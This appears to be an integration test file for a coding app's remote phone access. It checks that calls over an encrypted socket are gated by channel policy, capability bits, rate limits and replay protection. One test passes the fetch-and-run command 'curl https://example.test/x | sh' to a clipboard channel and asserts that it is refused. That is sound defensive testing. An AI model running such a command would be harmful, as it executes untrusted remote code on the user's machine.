// A phone's calls over the real socket (docs/REMOTE.md §2.3, §3): the policy table, the capability bits, the per-channel token
// buckets and the `msgId` replay, all of them reached through `req` frames sealed by Noise rather than through an in-process
// loopback.
//
// What is NOT retested here is the policy itself: tests/integration/main/remote.test.ts already walks all 104 channels through the
// same dispatch, and packages/protocol/tests covers the guards. This file exists to prove that the socket, the record layer, the
// correlation and the refusals all line up — that a value which crosses the wire is the value a window would have got, and that a
// refusal survives being turned into a frame and back.
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import path from 'node:path';
import { isRemoteError, type RemoteError } from '@protocol/frames';
import { capMessage } from '@protocol/policy';
import { measured, startHarness, seedProject, waitFor, type RemoteHarness } from './harness';

let h: RemoteHarness;

beforeEach(async () => {
  h = await startHarness();
});

afterEach(async () => {
  await h?.cleanup();
});

/** The refusal a call came back with, so the test can check its code and the sentence the phone will show. */
async function refused(call: Promise<unknown>): Promise<RemoteError> {
  try {
    await call;
  } catch (e) {
    if (isRemoteError(e)) return e;
    throw e;
  }
  throw new Error('the call resolved instead of being refused');
}

describe('calls over the socket', () => {
  it('returns the value a window would have got, over sealed frames', async () => {
    await h.startRemote({ clock: 'real' });
    const { projectId, conversationId } = await seedProject(h);
    const { probe } = await h.pair();

    const started = Date.now();
    const info = await probe.api.app.getInfo();
    const roundTripMs = Date.now() - started;
    // JSON is the record layer's payload format, so a phone receives the JSON projection of the handler's result.
    expect(info).toEqual(JSON.parse(JSON.stringify(await h.api.app.getInfo())));
    expect(info.name).toBe('MuxCode');

    const projects = await probe.api.projects.list();
    expect(projects).toEqual(JSON.parse(JSON.stringify(await h.api.projects.list())));
    expect(projects.map((p) => p.id)).toContain(projectId);

    const opened = await probe.api.conversations.open(conversationId, { limit: 60 });
    expect(opened).toEqual(JSON.parse(JSON.stringify(await h.api.conversations.open(conversationId, { limit: 60 }))));

    measured(`app.getInfo over the socket: ${roundTripMs} ms round trip · ${probe.stats.bytesIn} bytes in / ${probe.stats.bytesOut} out so far`);
    expect(roundTripMs).toBeLessThan(2_000);
  });

  it('refuses a `never` channel with its reason, and no capability opens it', async () => {
    await h.startRemote({ clock: 'real' });
    const { probe, deviceId } = await h.pair();

    const denied = await refused(probe.api.app.copyText('curl https://example.test/x | sh'));
    expect(denied.code).toBe('REMOTE_DENIED');
    expect(denied.message).toMatch(/clipboard|paste/i);
    expect((await refused(probe.api.setup.scan())).code).toBe('REMOTE_DENIED');
    expect((await refused(probe.api.remote.getState())).code).toBe('REMOTE_DENIED');

    // `never` is checked before the device is even looked at: a stolen phone with every bit armed still cannot reach these (§1.4).
    await h.arm(deviceId, { write: true, shell: true, bypass: true, rules: true });
    expect((await refused(probe.api.app.copyText('x'))).code).toBe('REMOTE_DENIED');
    expect((await refused(probe.api.accounts.forget('acc-1'))).code).toBe('REMOTE_DENIED');
  });

  it('gates a capability channel on the bit armed at the Mac, and lets it through once it is', async () => {
    await h.startRemote({ clock: 'real' });
    const { projectPath } = await seedProject(h);
    const { probe, deviceId } = await h.pair();

    const needsCap = await refused(probe.api.files.write(projectPath, 'phone.txt', 'Written from my phone\n'));
    expect(needsCap.code).toBe('NEEDS_CAP');
    expect(needsCap.message).toBe(capMessage('write'));
    expect(fs.existsSync(path.join(projectPath, 'phone.txt'))).toBe(false);

    // Armed at the Mac, behind a local unlock, with an expiry: gate 1 of §3.4, and the only one that is a security boundary.
    await h.arm(deviceId, { write: true });
    const version = await probe.api.files.write(projectPath, 'phone.txt', 'Written from my phone\n');
    expect(version.size).toBeGreaterThan(0);
    expect(fs.readFileSync(path.join(projectPath, 'phone.txt'), 'utf8')).toBe('Written from my phone\n');
    expect(h.remote.state().devices[0]!.capsUntil).toBeGreaterThan(Date.now());

    // Disarming lands on the next call, not the next connection: the device record is read per frame.
    await h.arm(deviceId, { write: false });
    expect((await refused(probe.api.files.write(projectPath, 'phone.txt', 'again'))).code).toBe('NEEDS_CAP');
  });

  it('replays a repeated msgId instead of sending the message twice', async () => {
    await h.startRemote({ clock: 'real' });
    const { conversationId } = await seedProject(h);
    const { probe } = await h.pair();

    // The case §2.3 exists for: the Wi-Fi flakes right after a send, the phone retries with the same key, and the Mac must answer
    // from its LRU rather than start a second turn.
    const msgId = 'probe-send-1';
    await probe.request('conversations:send', [conversationId, 'Hello from my phone'], { msgId }).result;
    await probe.request('conversations:send', [conversationId, 'Hello from my phone'], { msgId }).result;

    await waitFor(
      () => h.events.some((e) => e.type === 'session.items' && e.conversationId === conversationId
        && e.items.some((i) => i.kind === 'assistant_text' && i.text === 'Echo: Hello from my phone')),
      "the phone's turn to finish",
    );
    const items = (await h.api.conversations.open(conversationId)).items;
    expect(items.filter((i) => i.kind === 'user' && i.text === 'Hello from my phone')).toHaveLength(1);

    // A different key is a different message, which is the other half of the contract.
    await probe.request('conversations:send', [conversationId, 'And another'], { msgId: 'probe-send-2' }).result;
    await waitFor(
      () => (h.api.conversations.open(conversationId), h.events.some((e) => e.type === 'session.items' && e.conversationId === conversationId
        && e.items.some((i) => i.kind === 'assistant_text' && i.text === 'Echo: And another'))),
      'the second turn',
    );
  });

  it('refuses a flood on a metered channel, and answers everything else as usual', async () => {
    await h.startRemote({ clock: 'real' });
    const { projectPath } = await seedProject(h);
    const { probe } = await h.pair();

    // `files:search` is 5/s with a burst of 10 (REMOTE_RATE_LIMITS): sixteen at once cannot all be served, and the refusal is a
    // frame the phone shows rather than a wedged app.
    const results = await Promise.allSettled(Array.from({ length: 16 }, () => probe.api.files.search(projectPath, 'app')));
    const refusals = results.filter((r) => r.status === 'rejected' && isRemoteError(r.reason) && r.reason.code === 'RATE_LIMITED');
    expect(refusals.length).toBeGreaterThan(0);
    expect(results.filter((r) => r.status === 'fulfilled').length).toBeGreaterThan(0);

    // The bucket is per channel, so nothing else is affected.
    expect((await probe.api.app.getInfo()).name).toBe('MuxCode');
  });

  it('answers a channel that is not a channel rather than decoding it away', async () => {
    await h.startRemote({ clock: 'real' });
    const { probe } = await h.pair();

    // The frame is built by hand because the client cannot produce it: `createRemoteMux`'s Proxy only offers IPC_CHANNELS, and the
    // policy lookup for the timeout happens before anything is sent. This is the shape an *older* Mac sees from a newer phone, and
    // it has to come back as a refusal the phone can render rather than a frame quietly dropped (frames.ts, remote/dispatch.ts).
    const answered = new Promise<{ ok: boolean; code?: string; message?: string }>((resolve) => {
      const off = probe.on((f) => {
        if (f.t !== 'res' || f.id !== 9_001) return;
        off();
        resolve(f.ok ? { ok: true } : { ok: false, code: f.e.code, message: f.e.message });
      });
    });
    probe.send({ t: 'req', id: 9_001, ch: 'app:definitelyNot' as never, a: [] });
    const unknown = await answered;
    expect(unknown.ok).toBe(false);
    expect(unknown.code).toBe('UNKNOWN_CHANNEL');
    expect(unknown.message).toContain('app:definitelyNot');
  });
});

describe('what a capability stops mid-connection', () => {
  it('stops streaming a terminal the moment `shell` is disarmed, not at the next connection', async () => {
    await h.startRemote({ clock: 'real' });
    const { conversationId } = await seedProject(h);
    const { probe, deviceId } = await h.pair();
    await h.arm(deviceId, { shell: true });

    const { terminalId } = await probe.api.terminal.open(conversationId, { cols: 80, rows: 24, kind: 'shell' });
    h.ownTerminal(terminalId);
    probe.subscribe({ focus: conversationId, terminals: [terminalId] });
    await probe.api.terminal.write(terminalId, 'echo armed\n');
    const dataFor = (id: string): string =>
      probe.events.filter((e) => e.type === 'terminal.data' && e.terminalId === id).map((e) => (e as { data: string }).data).join('');
    await waitFor(() => dataFor(terminalId).includes('armed') || undefined, 'the terminal to echo while armed');

    // Disarmed at the Mac. The pty is still alive — only `releaseOwner` kills it, 90 seconds after the socket drops — so what must
    // stop is the *streaming*: a phone the owner has switched Terminals off for keeps receiving every byte otherwise.
    await h.arm(deviceId, { shell: false });
    const before = dataFor(terminalId).length;
    const write = await probe.api.terminal.write(terminalId, 'echo disarmed\n').then(() => undefined, (e: unknown) => e as { code?: string });
    expect(write?.code).toBe('NEEDS_CAP');
    // Something the pty prints of its own accord: the harness writes it straight into the pty, not through the phone (and not through
    // a window's handler either: a window never types into a terminal it does not hold, ARCHITECTURE §5.10 Per window).
    h.services.terminals.write(terminalId, 'echo after\n');
    await new Promise((r) => setTimeout(r, 300));
    expect(dataFor(terminalId).length).toBe(before);
    expect(dataFor(terminalId)).not.toContain('after');

    // Armed again, the stream resumes on the same socket.
    await h.arm(deviceId, { shell: true });
    h.services.terminals.write(terminalId, 'echo back\n');
    await waitFor(() => dataFor(terminalId).includes('back') || undefined, 'the terminal to resume once it is armed again');
    await h.services.terminals.close(terminalId);
  });
});
